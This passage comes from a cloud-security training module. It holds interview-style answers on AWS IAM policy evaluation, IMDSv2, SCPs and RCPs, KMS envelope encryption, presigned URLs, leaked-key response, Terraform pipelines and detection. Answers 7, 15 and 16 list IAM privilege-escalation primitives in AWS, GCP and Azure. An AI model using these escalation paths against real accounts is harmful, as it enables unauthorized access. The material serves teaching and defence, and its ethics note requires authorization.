It requires a `PUT /latest/api/token` with a custom header `X-aws-ec2-metadata-token-ttl-seconds`, rejects that PUT if `X-Forwarded-For` is present (proxies), returns the token in a packet with IP TTL = hop limit (default 1), and then requires `X-aws-ec2-metadata-token` on every GET. A typical SSRF can only cause GETs to chosen URLs with no custom headers, so it can't get a token. Open proxies add XFF, and containers one hop away don't receive the token response at hop limit 1. It doesn't stop RCE on the instance, SSRF bugs that let the attacker set method and headers (on the host network, or with hop limit ≥ 2), or credential theft from other places such as env vars and the ECS/EKS credential endpoints.
</details>

<details><summary>7. A developer says "I'll add Allow NotAction iam:* so the team can do everything but IAM". What do you say?</summary>

That grants every non-IAM action in every service, including ones AWS launches next year. It includes `organizations:LeaveOrganization`, `sts:AssumeRole` into any trusting role, `kms:Decrypt` on keys that delegate to IAM, `secretsmanager:GetSecretValue` on everything, `ssm:SendCommand` to admin instances, and `cloudformation:CreateStack` with existing privileged service roles. Several of those are escalation paths that make the IAM exclusion meaningless. Use explicit Allows for what's needed. `NotAction` belongs in **Deny** statements in guardrails (e.g. "deny everything except global services outside approved regions").
</details>

<details><summary>8. A bucket policy names <code>arn:aws:iam::111122223333:root</code> as principal. Who can access the bucket?</summary>

Any principal in account 111122223333 whose **identity** policies also allow the action. Naming the account root in a resource policy delegates the decision to that account's IAM. It doesn't mean "the root user". If the bucket is in the same account, it effectively adds nothing beyond the identity policies. If it's another account, it's the cross-account trust half, and the other account's admins decide who in their account gets access.
</details>

<details><summary>9. How would you let developers create IAM roles for their Lambdas without letting them become admin?</summary>

Permission boundaries. Allow `iam:CreateRole`/`AttachRolePolicy`/`PutRolePolicy` only on a path like `role/app/*` and only with the condition `iam:PermissionsBoundary = arn:...:policy/AppBoundary`. Deny modifying or deleting the boundary policy and removing boundaries from roles. Allow `iam:PassRole` only on `role/app/*` with `iam:PassedToService = lambda.amazonaws.com`. Back it with an SCP protecting the boundary policy itself. Then any role a developer creates is capped by the boundary regardless of what they attach.
</details>

<details><summary>10. What are RCPs and what problem do they solve that SCPs can't?</summary>

Resource control policies are org policies evaluated on the resource side for supported services (initially S3, STS, KMS, SQS and Secrets Manager). SCPs only constrain principals **in** your org. They can't stop an external account from using a bucket policy that you (mistakenly) opened to them. An RCP like "Deny when `aws:PrincipalOrgID` ≠ my org, unless the caller is an AWS service" enforces a data perimeter centrally: even a `"Principal": "*"` bucket policy can't expose data to outsiders.
</details>

<details><summary>11. Explain envelope encryption with KMS and the role of encryption context.</summary>

The app calls `GenerateDataKey` and receives a plaintext data key and the same key encrypted under the KMS key. It encrypts data locally with AES-GCM using the plaintext key, stores the ciphertext plus the wrapped key, and discards the plaintext key. To decrypt, it sends the wrapped key to KMS `Decrypt` (authorized by key policy and IAM) and uses the returned data key locally. Encryption context is non-secret AAD bound to the wrapped key. Decryption requires the same context, it's logged in CloudTrail, and policies can require it (`kms:EncryptionContext:tenant`), so one service can't decrypt another tenant's data with the same key.
</details>

<details><summary>12. What's dangerous about presigned URLs and how do you use them safely?</summary>

They are bearer credentials carrying the signer's authority for one operation on one key, valid up to 7 days (or until the signing session expires). The common bug is presigning a user-supplied key without an authorization check (IDOR), producing long-lived links that bypass the app's authz. They also leak via logs, referrers and browser history. Use them safely: authorize before signing, derive the key server-side, short expiry (minutes), `ResponseContentDisposition: attachment`, a signer role scoped to the tenant prefix, and optionally a bucket-policy Deny on `s3:signatureAge`.
</details>

<details><summary>13. You find an AKIA access key in a public GitHub repo. What do you do, in order?</summary>

(1) Contain: deactivate the key immediately (`aws iam update-access-key --status Inactive`), then delete it after confirming impact. If it's a role-related leak, revoke active sessions (the "Revoke active sessions" action adds a deny with `aws:TokenIssueTime`). (2) Scope: identify the owner and permissions, and query CloudTrail by `accessKeyId` across all regions for every call since the commit time. Look for persistence: new users, keys, roles, login profiles, trust policy changes, Lambda/EC2 created, and (on GitHub) the public exposure time. (3) Eradicate persistence and rotate anything the key could read (secrets, DB credentials). (4) Recover and improve: replace user keys with SSO/OIDC federation, enable secret scanning and push protection, and alert on `AKIA` use from unusual IPs. AWS often also quarantines exposed keys automatically by attaching `AWSCompromisedKeyQuarantine`. Don't rely on that.
</details>

<details><summary>14. How do SCPs interact with the root user and the management account?</summary>

SCPs apply to all principals in member accounts, **including** the member account's root user, which is why "deny root" SCPs work. They don't apply to the management account at all (no principal there is restricted by SCPs), and they don't restrict service-linked roles. Best practice is to keep no workloads in the management account, centralize root access management (AWS now supports removing root credentials from member accounts), and lock the management root with MFA.
</details>

<details><summary>15. How would you design detection for IAM privilege escalation?</summary>

Use CloudTrail management events (org trail, all regions) into a SIEM or Athena. Write rules for the escalation primitives: `CreatePolicyVersion` with `setAsDefault`, `SetDefaultPolicyVersion`, `Attach/Put*Policy` (especially admin policies, or self-targeting), `CreateAccessKey`/`CreateLoginProfile` on other users, `UpdateAssumeRolePolicy`, removal of boundaries, and `CreateFunction`/`RunInstances`/`UpdateFunctionCode` with privileged roles. Enrich with whether the actor is a known admin or automation role. Add GuardDuty anomaly findings and Access Analyzer. Validate the rules with Stratus Red Team detonations in a sandbox (purple-team, Module 18), and measure time-to-detect.
</details>

<details><summary>16. How does privilege escalation look different in GCP and Azure?</summary>

GCP: bindings are inherited down the hierarchy, so `setIamPolicy` on a folder or project is the jackpot. `iam.serviceAccounts.actAs` is PassRole. `iam.serviceAccountKeys.create` and `iam.serviceAccounts.getAccessToken`/`signJwt` let you become a service account directly, and custom role updates (`iam.roles.update`) can add permissions. Azure: anything with `Microsoft.Authorization/roleAssignments/write` (Owner, User Access Administrator) can grant itself anything at that scope. Contributor can't assign roles but can use VM run-command, Automation or Function code deployment on resources with privileged managed identities. Entra ID app registrations with `Application.ReadWrite.All` can add credentials to privileged service principals.
</details>

<details><summary>17. How do you secure a Terraform pipeline?</summary>

Remote state in an encrypted, access-controlled, versioned backend (state holds secrets). CI authenticates via OIDC federation to a **read-only plan role** and a separate **apply role**, the latter usable only from the protected branch or environment with required review. Scan HCL statically and scan the rendered plan with policy-as-code, blocking on critical findings. Pin provider and module versions with lockfile hashes. Don't run `plan` with secrets on untrusted fork PRs (plans can execute code through providers and the `external` data source). Detect drift with AWS Config / `terraform plan -detailed-exitcode` on a schedule.
</details>

<details><summary>18. What is a data perimeter in AWS?</summary>

A set of preventive guardrails ensuring that only **trusted identities** access **trusted resources** from **expected networks**. Identity perimeter: RCPs/resource policies requiring `aws:PrincipalOrgID` (with an exception for AWS services). Resource perimeter: SCPs and VPC endpoint policies requiring `aws:ResourceOrgID`, so your principals can't write to foreign buckets. Network perimeter: resource policies requiring `aws:SourceVpce`/`aws:SourceIp`, or SCPs requiring `aws:EC2InstanceSourceVPC` for instance credentials. It turns credential theft and misconfigured `*` policies from breaches into denied requests.
</details>

## Further reading

- AWS IAM User Guide: *Policy evaluation logic*, *Cross-account policy evaluation logic*, *IAM JSON policy elements: Condition operators*, *Permissions boundaries for IAM entities* — https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_policies_evaluation-logic.html
- AWS Organizations: *Service control policies* and *Resource control policies* — https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_rcps.html
- AWS whitepaper: *Building a data perimeter on AWS*; example policies at https://github.com/aws-samples/data-perimeter-policy-examples
- AWS: *The confused deputy problem* and *How to use an external ID* — https://docs.aws.amazon.com/IAM/latest/UserGuide/confused-deputy.html
- AWS EC2: *Use IMDSv2*, and the AWS Security Blog post "Add defense in depth against open firewalls, reverse proxies, and SSRF vulnerabilities with enhancements to the EC2 Instance Metadata Service" (Nov 2019)
- Rhino Security Labs, *AWS IAM Privilege Escalation – Methods and Mitigation* (Spencer Gietzen) and the Pacu and CloudGoat repos
- NCC Group, *PMapper*; Datadog, *Stratus Red Team*; Prowler; Cloudsplaining
- U.S. v. Paige Thompson indictment (W.D. Wash., 2019) and Capital One's public statements; *A Case Study of the Capital One Data Breach* (Novaes Neto, Madnick et al., MIT CAMS, 2020)
- AWS KMS Developer Guide: *Envelope encryption*, *Encryption context*, *Key policies*
- Google Cloud IAM docs (*IAM overview*, *Deny policies*, *Workload Identity Federation*); Microsoft *Azure RBAC* and *Azure Instance Metadata Service* docs
- Open Policy Agent docs (*Terraform* tutorial), Checkov docs (*Terraform plan scanning*, *custom policies*)

## Ethics & legal note

Everything here is for systems **you own or are explicitly authorized to test**. Probing someone else's cloud account, using a leaked key you found on GitHub "to check if it works", or enumerating other people's buckets is unauthorized access under laws like the CFAA (US) and the Computer Misuse Act (UK), whatever your intent. If you find exposed credentials or data, report them through the owner's security contact or bug bounty program without using them. All labs here run on `127.0.0.1` or against simulated accounts. For real-cloud practice use **your own** sandbox account with billing alerts, and run CloudGoat's `destroy` when you're done. Cloud provider penetration-testing policies (AWS, GCP, Azure) also limit what you may do even in your own account (no DoS, no attacking the provider's infrastructure), so read them first.
